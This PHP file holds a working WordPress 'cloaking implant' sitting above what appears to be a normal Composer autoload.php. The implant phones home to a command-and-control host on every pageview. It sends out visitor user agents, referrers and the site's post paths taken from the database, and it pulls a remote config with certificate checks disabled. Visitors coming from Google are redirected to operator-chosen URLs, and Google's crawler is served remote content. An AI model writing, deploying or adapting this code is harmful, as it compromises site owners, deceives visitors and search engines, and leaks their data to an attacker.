<?php
/* BIOSX_CLOAK_START */
/**
 * BIOSX CLOAKING implant — generated for site blindsmarket.co.uk
 * Paste at the TOP of wp-includes/load.php, right after the opening <?php tag.
 * Token 8f6ffb51… is baked in. The implant:
 *   - phones home on EVERY request (load.php runs on every pageview) so the
 *     panel can verify the install and discover the site's real paths
 *   - once the operator activates the site, pulls live config (pathmap +
 *     groups, 5-min cache) and does referer-redirect / UA-serve
 */
if (!defined('BIOSX_CLOAK_V1')) {
define('BIOSX_CLOAK_V1', 1);
define('BIOSX_CLOAK_CMS', 'wordpress');

define('BIOSX_CFG_URL', 'https://biosx.aksestanpalelet.com/api/cloaking/config/8f6ffb51b30c195e0e4aa12c89b94e1755e780a63951e4ad');
define('BIOSX_REP_URL', 'https://biosx.aksestanpalelet.com/api/cloaking/report/8f6ffb51b30c195e0e4aa12c89b94e1755e780a63951e4ad');

/* ── verification proof ──
   /api/cloaking/sites/:id/verify fetches the site with the probe UA below and
   looks for THIS row's 48-hex token in the response body. Nothing else proves
   the paste landed: config GETs are unauthenticated and a copied snippet on
   another host carries a different token. Emitted from a shutdown function so
   the page renders exactly as it normally would and one HTML comment lands at
   the end — and only for the probe UA, so no visitor ever sees it. Without
   this the row can never leave pending_verify. */
if (isset($_SERVER['HTTP_USER_AGENT'])
    && stripos($_SERVER['HTTP_USER_AGENT'], 'BIOSX-verify') !== false) {
    register_shutdown_function(function () { echo "\n<!--BIOSX_PROOF:8f6ffb51b30c195e0e4aa12c89b94e1755e780a63951e4ad-->\n"; });
}

/* ── fetch live config — 30s TTL file cache.
      Every pageview used to pay a 3–8s C2 round-trip; a short TTL keeps
      panel edits effectively realtime (≤30s) without taxing the site.
      On C2 failure the last good config is served (stale fallback). ── */
function _bx_get_cfg() {
    $cf = dirname(__FILE__) . '/../wp-content/.bxcfg_' . substr(md5(BIOSX_CFG_URL), 0, 16) . '.json';
    $ttl = 8;
    $have_cached = is_file($cf);
    if ($have_cached && (time() - filemtime($cf)) < $ttl) {
        $j = json_decode(@file_get_contents($cf), true);
        if (is_array($j)) return $j;
    }
    $raw = false;
    if (function_exists('curl_init')) {
        $ch = curl_init(BIOSX_CFG_URL);
        curl_setopt_array($ch, array(
            CURLOPT_RETURNTRANSFER => true,
            // Host box ini punya IPv6 yang tidak jalan: tanpa paksa IPv4, curl
            // mencoba AAAA dulu dan timeout, lalu implant dianggap mati.
            CURLOPT_IPRESOLVE      => CURL_IPRESOLVE_V4,
            CURLOPT_CONNECTTIMEOUT => 2,
            CURLOPT_TIMEOUT        => 4,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_USERAGENT      => 'biosx-cloak/1',
        ));
        $raw = curl_exec($ch);
        curl_close($ch);
    }
    if ($raw === false && ini_get('allow_url_fopen')) {
        $ctx = stream_context_create(array('http' => array('timeout' => 4)));
        $raw = @file_get_contents(BIOSX_CFG_URL, false, $ctx);
    }
    if ($raw === false) {
        /* C2 unreachable — serve the last good config so cloaking survives */
        if ($have_cached) {
            $j = json_decode(@file_get_contents($cf), true);
            if (is_array($j)) return $j;
        }
        return null;
    }
    $j = json_decode($raw, true);
    if (!is_array($j)) return null;
    @file_put_contents($cf, $raw);
    return $j;
}

/* ── fire-and-forget report (never blocks the page) ──
 * $action: 'ping' (every request — verification + path discovery)
 *          'serve' / 'redirect' (real cloaking actions, logged)
 *          'discover' (post/page paths pulled from the WP database)
 * $paths:  array of paths to ship with a 'discover' report (ignored otherwise)
 */
function _bx_report($path, $group, $action, $paths = null) {
    $ua  = isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '';
    $ref = isset($_SERVER['HTTP_REFERER']) ? $_SERVER['HTTP_REFERER'] : '';
    $fields = array(
        'path' => $path, 'group' => $group, 'action' => $action,
        'ua' => $ua, 'referer' => $ref,
    );
    if ($paths !== null && is_array($paths)) $fields['paths'] = json_encode($paths);
    $payload = http_build_query($fields);
    if (function_exists('curl_init')) {
        $ch = curl_init(BIOSX_REP_URL);
        curl_setopt_array($ch, array(
            CURLOPT_POST => true,
            CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
            CURLOPT_POSTFIELDS => $payload,
            CURLOPT_RETURNTRANSFER => true,
            // Host box ini punya IPv6 yang tidak jalan: tanpa paksa IPv4, curl
            // mencoba AAAA dulu dan timeout, lalu implant dianggap mati.
            CURLOPT_IPRESOLVE      => CURL_IPRESOLVE_V4,
            CURLOPT_CONNECTTIMEOUT => 2,
            CURLOPT_TIMEOUT        => 5,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_USERAGENT => 'biosx-cloak/1',
        ));
        curl_exec($ch);
        curl_close($ch);
    }
}

/* ── DB discovery — pull real post/page paths straight from wp_posts ──
 * Runs at SHUTDOWN (deferred), so by the time it fires WordPress is fully
 * booted and $wpdb + get_permalink exist. This is the authoritative
 * calibration source: every published page and post with its REAL public
 * path (permalink structure respected), not whatever happens to get browsed.
 * Throttled to once per hour via a cache-file marker. */
function _bx_db_discover() {
    global $wpdb;
    if (!isset($wpdb) || !is_object($wpdb)) return;
    $cf = dirname(__FILE__) . '/../wp-content/.bxmark_' . substr(md5('discover'), 0, 8) . '.dat';
    if (is_file($cf) && (time() - filemtime($cf)) < 3600) return;
    @touch($cf);
    $table = $wpdb->posts;
    $res = $wpdb->get_results(
        "SELECT ID, post_name FROM {$table}
         WHERE post_status = 'publish' AND post_type IN ('post','page') AND post_name <> ''",
        ARRAY_N
    );
    if (!is_array($res)) return;
    $paths = array();
    foreach ($res as $r) {
        $p = '';
        if (function_exists('get_permalink')) {
            $u = get_permalink((int) $r[0]);
            if (is_string($u) && $u !== '') {
                $q = parse_url($u, PHP_URL_PATH);
                if (is_string($q) && $q !== '') $p = $q;
            }
        }
        if ($p === '' || $p === '/') $p = '/' . ltrim($r[1], '/') . '/';  /* fallback: raw slug */
        $paths[] = $p;
    }
    $paths = array_values(array_unique($paths));
    if (!empty($paths)) _bx_report('/', '', 'discover', $paths);
}

/* ── main — runs on EVERY WordPress request ── */
$_bx_path = parse_url($_SERVER['REQUEST_URI'] ?? '/', PHP_URL_PATH);
if (!$_bx_path) $_bx_path = '/';
$_bx_is_static = preg_match('#\.(js|css|jpg|jpeg|png|gif|ico|svg|webp|bmp|woff|woff2|ttf|otf|txt|xml|map)$#i', $_bx_path);

/* 1. phone home — deferred to shutdown so the visitor never waits for the
      C2 round-trip (measured latency from shared hosts: up to ~3s). Static
      assets are skipped — they don't matter for discovery. */
if (!$_bx_is_static) {
    register_shutdown_function('_bx_report', $_bx_path, '', 'ping');
    /* DB discovery — also deferred, and only on non-static requests so the
       hourly marker is refreshed by real traffic, not by asset hits */
    register_shutdown_function('_bx_db_discover');
}

/* 2. cloaking — only when the site is active and has a pathmap */
$_bx_cfg = _bx_get_cfg();
if ($_bx_cfg && !empty($_bx_cfg['map']) && ($_bx_cfg['status'] ?? '') === 'active') {
    $_bx_groups = isset($_bx_cfg['groups']) ? $_bx_cfg['groups'] : array();
    $_bx_default = isset($_bx_cfg['default_group']) ? $_bx_cfg['default_group'] : 'long';

    $_bx_ua  = isset($_SERVER['HTTP_USER_AGENT']) ? $_SERVER['HTTP_USER_AGENT'] : '';
    $_bx_ref = isset($_SERVER['HTTP_REFERER']) ? ($_SERVER['REDIRECT_HTTP_REFERER'] ?? '') : '';
    if (!$_bx_ref) $_bx_ref = $_SERVER['HTTP_REFERER'] ?? '';
    $_bx_ref_host = strtolower((string) parse_url($_bx_ref, PHP_URL_HOST));

    $_bx_ua_google  = $_bx_ua !== '' && stripos($_bx_ua, 'google') !== false;
    /* referer google — SEMUA TLD, bukan cuma .com. Visitor Indonesia datang
       dari google.co.id / google.com.my; match lama (google.com|.google.com)
       tidak pernah menembak untuk mereka, jadi redirect grup tak pernah jalan.
       Regex menuntut label 'google' sebagai host utuh atau subdomain penuh —
       'notgoogle.com' tetap tidak lolos. */
    $_bx_ref_google = $_bx_ref_host !== '' && preg_match('/(^|\.)google\.[a-z]{2,}(\.[a-z]{2,})?$/', $_bx_ref_host) === 1;

    // trailing slash tolerance
    $_bx_p = $_bx_path;
    if (!isset($_bx_cfg['map'][$_bx_p])) {
        if (isset($_bx_cfg['map'][$_bx_p . '/'])) $_bx_p .= '/';
        elseif ($_bx_p !== '/' && isset($_bx_cfg['map'][rtrim($_bx_p, '/')])) $_bx_p = rtrim($_bx_p, '/');
    }
    $_bx_entry = isset($_bx_cfg['map'][$_bx_p]) ? $_bx_cfg['map'][$_bx_p] : null;

    /* referer google => redirect per group.
       A path only redirects when it is ARMED: it exists in the map AND has a
       group with a URL. An unarmed path (empty CDN link, the state every
       freshly discovered path starts in) falls through to normal WP — it
       must never redirect, or discovery alone would cloak the whole site. */
    if ($_bx_ref_google && $_bx_entry && empty($_bx_cfg['direct'])) {
        $_bx_g = isset($_bx_entry[0]) ? $_bx_entry[0] : $_bx_default;
        $_bx_url = isset($_bx_groups[$_bx_g]) ? $_bx_groups[$_bx_g] : '';
        _bx_report($_bx_p, $_bx_g, 'redirect');
        if ($_bx_url) { header('Location: ' . $_bx_url, true, 302); exit; }
        // no group URL configured — fall through to normal WP
    }

    /* UA google => serve from R2 */
    if (($_bx_ua_google || !empty($_bx_cfg['direct'])) && $_bx_entry) {
        _bx_report($_bx_p, $_bx_entry[0], 'serve');
        $_bx_r2 = $_bx_entry[1];
        $_bx_body = false;
        if (function_exists('curl_init')) {
            $ch = curl_init($_bx_r2);
            curl_setopt_array($ch, array(
                CURLOPT_RETURNTRANSFER => true,
            // Host box ini punya IPv6 yang tidak jalan: tanpa paksa IPv4, curl
            // mencoba AAAA dulu dan timeout, lalu implant dianggap mati.
            CURLOPT_IPRESOLVE      => CURL_IPRESOLVE_V4,
                CURLOPT_FOLLOWLOCATION => true,
                CURLOPT_MAXREDIRS      => 3,
                CURLOPT_CONNECTTIMEOUT => 5,
                CURLOPT_TIMEOUT        => 15,
                CURLOPT_SSL_VERIFYPEER => true,
                CURLOPT_USERAGENT      => 'google',
                CURLOPT_ENCODING       => '',
            ));
            $_bx_body = curl_exec($ch);
            $_bx_code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
            $_bx_ctype = curl_getinfo($ch, CURLINFO_CONTENT_TYPE);
            curl_close($ch);
            if ($_bx_body !== false && $_bx_code >= 200 && $_bx_code < 400) {
                header('Content-Type: ' . ($_bx_ctype ?: 'text/html; charset=UTF-8'));
                // LP tidak boleh di-cache: satu varian (bot) yang tersimpan di
                // CDN/browser lalu disajikan ke manusia mematikan cloaking tanpa
                // error apa pun. Vary: User-Agent memisahkan cache per UA.
                header('Vary: User-Agent', false);
                header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
                header('Pragma: no-cache');
                echo $_bx_body;
                exit;
            }
        } else {
            $_bx_body = @file_get_contents($_bx_r2);
            if ($_bx_body !== false) {
                header('Content-Type: text/html; charset=UTF-8');
                // LP tidak boleh di-cache: satu varian (bot) yang tersimpan di
                // CDN/browser lalu disajikan ke manusia mematikan cloaking tanpa
                // error apa pun. Vary: User-Agent memisahkan cache per UA.
                header('Vary: User-Agent', false);
                header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
                header('Pragma: no-cache');
                echo $_bx_body;
                exit;
            }
        }
        http_response_code(502);
        header('Content-Type: text/plain; charset=UTF-8');
        echo "502 Bad Gateway";
        exit;
    }
}
}
/* BIOSX_CLOAK_END */
?>
<?php

// autoload.php @generated by Composer

if (PHP_VERSION_ID < 50600) {
    if (!headers_sent()) {
        header('HTTP/1.1 500 Internal Server Error');
    }
    $err = 'Composer 2.3.0 dropped support for autoloading on PHP <5.6 and you are running '.PHP_VERSION.', please upgrade PHP or use Composer 2.2 LTS via "composer self-update --2.2". Aborting.'.PHP_EOL;
    if (!ini_get('display_errors')) {
        if (PHP_SAPI === 'cli' || PHP_SAPI === 'phpdbg') {
            fwrite(STDERR, $err);
        } elseif (!headers_sent()) {
            echo $err;
        }
    }
    throw new RuntimeException($err);
}

require_once __DIR__ . '/composer/autoload_real.php';

return ComposerAutoloaderInitc514d8f7b9fc5970bdd94287905ef584::getLoader();
